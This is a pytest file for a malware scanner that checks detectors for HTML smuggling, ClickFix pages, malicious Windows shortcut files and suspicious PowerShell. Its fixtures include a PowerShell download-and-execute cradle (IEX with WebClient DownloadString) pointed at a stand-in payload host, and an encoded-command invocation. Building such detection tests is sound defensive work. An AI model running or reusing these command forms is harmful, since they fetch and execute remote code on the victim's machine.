"""Byte-level tests: WP-2 text builders -> TEXT/SCRIPT analyzers -> SCR/HTM/WIN checks."""

from __future__ import annotations

from tests.checks.scr._wp4 import analyzed_ctx, check_outcome
from tests.fixtures.builders import text

from malscope.checks.htm import htm_001_html_smuggling as h1
from malscope.checks.htm import htm_003_clickfix as h3
from malscope.checks.htm import htm_008_svg_active_content as h8
from malscope.checks.scr import scr_002_ps_encoded_command as s2
from malscope.checks.scr import scr_005_download_execute as s5
from malscope.checks.scr import scr_019_hta_hidden_window as s19
from malscope.checks.win import win_001_url_shortcut_target as w1
from malscope.checks.win import win_002_iconfile_unc as w2
from malscope.checks.win import win_003_library_remote as w3
from malscope.checks.win import win_004_msc_script as w4
from malscope.core.enums import CheckStatus
from malscope.core.enums import Severity as Sev
from malscope.core.filetypes import FileType as T
from malscope.core.modelkeys import SCRIPT, TEXT


def test_scripts_bytes() -> None:
    cmd = f"powershell.exe -nop -enc {text.ps_encoded_command()}".encode()
    check_outcome(s2.scr_ps_encoded_command, analyzed_ctx(T.BAT, cmd, (TEXT, SCRIPT)), Sev.HIGH)
    ps = text.make_script(
        "ps1", "IEX (New-Object Net.WebClient).DownloadString('http://payload.example.invalid/x')"
    )
    check_outcome(s5.scr_download_execute, analyzed_ctx(T.PS1, ps, (TEXT, SCRIPT)), Sev.CRITICAL)
    out = s19.scr_hta_hidden_window(analyzed_ctx(T.HTA, text.make_hta(), (TEXT, SCRIPT)))
    assert out.status in (CheckStatus.HIT, CheckStatus.PASSED)


def test_html_bytes() -> None:
    check_outcome(
        h1.htm_html_smuggling, analyzed_ctx(T.HTML, text.make_html_smuggling(), (TEXT,)), Sev.HIGH
    )
    check_outcome(
        h3.htm_clickfix, analyzed_ctx(T.HTML, text.make_clickfix_html(), (TEXT,)), Sev.CRITICAL
    )
    assert (
        h8.htm_svg_active_content(analyzed_ctx(T.SVG, text.make_svg_script(), (TEXT,))).status
        is CheckStatus.HIT
    )


def test_winshortcut_bytes() -> None:
    check_outcome(
        w1.win_url_shortcut_target, analyzed_ctx(T.URL, text.make_url_file(), (TEXT,)), Sev.HIGH
    )
    check_outcome(w2.win_iconfile_unc, analyzed_ctx(T.URL, text.make_url_file(), (TEXT,)), Sev.HIGH)
    check_outcome(w2.win_iconfile_unc, analyzed_ctx(T.SCF, text.make_scf(), (TEXT,)), Sev.HIGH)
    check_outcome(
        w3.win_library_remote, analyzed_ctx(T.LIBRARY_MS, text.make_library_ms(), (TEXT,)), Sev.HIGH
    )
    check_outcome(w4.win_msc_script, analyzed_ctx(T.MSC, text.make_msc(), (TEXT,)), Sev.CRITICAL)
    safe = text.make_url_file(url="https://example.invalid/", icon=None)
    check_outcome(w1.win_url_shortcut_target, analyzed_ctx(T.URL, safe, (TEXT,)), None)
